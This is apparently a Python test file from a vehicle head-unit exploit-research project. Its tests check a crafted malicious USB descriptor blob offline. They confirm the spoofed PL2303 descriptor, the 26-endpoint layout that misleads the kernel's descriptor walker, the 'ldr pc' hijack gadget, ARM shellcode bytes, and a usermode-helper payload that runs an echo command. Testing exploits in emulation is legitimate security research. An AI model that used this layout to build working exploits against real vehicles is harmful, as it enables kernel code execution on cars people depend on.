"""Offline tests for the QEMU malicious-USB device-model blob (T-EXPLOIT-1/2).

Everything here is byte-crafting and parsing; no QEMU, no firmware writes,
nothing touches a vehicle.
"""
import importlib.util
import struct
import sys
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO / 'tools'))

import gen_usb_overflow_blob as gen  # noqa: E402

# The research repo (lab/gen_blob.py) moved to the private nac-exploit-lab
# repo on 2026-11-28; resolve it through the tool's locator and skip cleanly
# when that checkout is absent.
try:
    GB = gen.load_gen_blob()
except FileNotFoundError:
    GB = None

_SKIP = unittest.skipIf(
    GB is None,
    'research repo moved to nac-exploit-lab (private); set NAC_LAB_DIR '
    'to its checkout to run these offline checks')
BLOB_LEN = 252
STRIDE = 44
EXTRA_OFF = 32
R4_CHUNK = 17
HIJACK = 25
HELPER = gen.HELPER_CAR
MARKER = b'NAC_USB_OVERFLOW_RAN'


def build_blob(cmd=b'echo NAC_USB_OVERFLOW_RAN>/dev/console'):
    blob_file, total, ldr_off = GB.build((26, HIJACK, HELPER, cmd.decode()))
    return blob_file, total, ldr_off


def parse_like_qemu_model(blob_file):
    """Parse exactly the way dev-nac-usb-overflow.c realize() does."""
    assert len(blob_file) >= 4 + 9 + 18
    off = 4
    assert blob_file[off] == 9 and blob_file[off + 1] == 2
    total = blob_file[off + 2] | (blob_file[off + 3] << 8)
    cfg = blob_file[off:off + total]
    off += total
    dev_len = blob_file[off]
    assert dev_len >= 18 and blob_file[off + 1] == 1
    dev = blob_file[off:off + dev_len]
    return cfg, dev, total


@_SKIP
class BlobLayout(unittest.TestCase):
    def setUp(self):
        self.blob_file, self.total, self.ldr_off = build_blob()

    def test_file_layout_matches_device_model(self):
        cfg, dev, total = parse_like_qemu_model(self.blob_file)
        self.assertEqual(total, self.total)
        self.assertEqual(len(cfg), self.total)
        self.assertEqual(len(dev), 18)

    def test_device_descriptor_is_pl2303(self):
        cfg, dev, _ = parse_like_qemu_model(self.blob_file)
        vid, pid = struct.unpack_from('<HH', dev, 8)
        self.assertEqual((vid, pid), (0x067b, 0x2303))
        self.assertEqual(dev[0], 18)
        self.assertEqual(dev[7], 64)   # bMaxPacketSize0
        self.assertEqual(dev[5], 0)
        self.assertEqual(dev[17], 1)   # bNumConfigurations

    def test_kernel_walker_lands_on_all_26_endpoints(self):
        cfg, _, _ = parse_like_qemu_model(self.blob_file)
        landings = GB.walk_check(cfg, 26)
        eps = [l for l in landings if l[2] == 5]
        self.assertEqual(len(eps), 26)

    def test_hijack_chunk_gadget(self):
        cfg, _, _ = parse_like_qemu_model(self.blob_file)
        landings = GB.walk_check(cfg, 26)
        eps = [l for l in landings if l[2] == 5]
        # last bulk-IN descriptor is the hijack chunk (index HIJACK = 25)
        pos, blen, _ = eps[HIJACK]
        self.assertEqual(blen, 9)
        word4 = struct.unpack_from('<I', cfg, pos + 4)[0]
        expected = 0xE594F000 | ((HIJACK - R4_CHUNK) * STRIDE + EXTRA_OFF)
        self.assertEqual(word4, expected)
        self.assertEqual(self.ldr_off, (HIJACK - R4_CHUNK) * STRIDE + EXTRA_OFF)

    def test_trailing_blob_intact_after_walk(self):
        cfg, _, _ = parse_like_qemu_model(self.blob_file)
        landings = GB.walk_check(cfg, 26)
        last_pos, last_len, _ = landings[-1]
        # the blob is the walker's final landing: bLength 0xFC doubles as a
        # length the kernel walker accepts, so the whole blob is kept as the
        # last endpoint's `extra` bytes
        blob = cfg[last_pos:last_pos + last_len]
        self.assertEqual(last_len, BLOB_LEN)
        self.assertEqual(len(blob), BLOB_LEN)
        # blob header doubles as `mov r0,#252` (bLength 0xFC, type 0x00)
        self.assertEqual(blob[0], 0xFC)
        self.assertEqual(blob[1], 0x00)
        self.assertEqual(struct.unpack_from('<I', blob, 0)[0], 0xE3A000FC)
        # payload argv must reference the shipped-kernel UMH address
        self.assertIn(struct.pack('<I', HELPER), blob)
        self.assertIn(MARKER, blob)

    def test_blob_pc_target_is_word_aligned(self):
        # ldr pc,[r4,#off] flips to Thumb if the extra-blob offset is odd;
        # gen_blob.pad_cmd pads CMD so the blob base is 4-aligned. We can only
        # check what we control offline: the gadget word itself.
        self.assertEqual(self.ldr_off & 3, 0)
        cfg, _, _ = parse_like_qemu_model(self.blob_file)
        landings = GB.walk_check(cfg, 26)
        last_pos, last_len, _ = landings[-1]
        self.assertEqual(last_len, BLOB_LEN)


@_SKIP
class EmuPresets(unittest.TestCase):
    def test_marker_preset_bytes(self):
        blob_file, total, ldr_off = GB.build(gen.EMU_PRESETS['marker'])
        self.assertIn(MARKER, blob_file)
        self.assertIn(struct.pack('<I', HELPER), blob_file)
        cfg = blob_file[4:4 + total]
        GB.walk_check(cfg, 26)

    def test_gen_tool_writes_blob(self):
        import tempfile
        with tempfile.TemporaryDirectory() as d:
            out = Path(d) / 'blob.bin'
            argv = [sys.argv[0], 'marker', str(out)]
            old_argv = sys.argv
            sys.argv = ['gen_usb_overflow_blob.py', 'marker', str(out)]
            try:
                rc = gen.main()
            finally:
                sys.argv = old_argv
            self.assertEqual(rc, 0)
            blob_file, total, _ = build_blob()
            self.assertEqual(out.read_bytes(), blob_file)


if __name__ == '__main__':
    unittest.main()
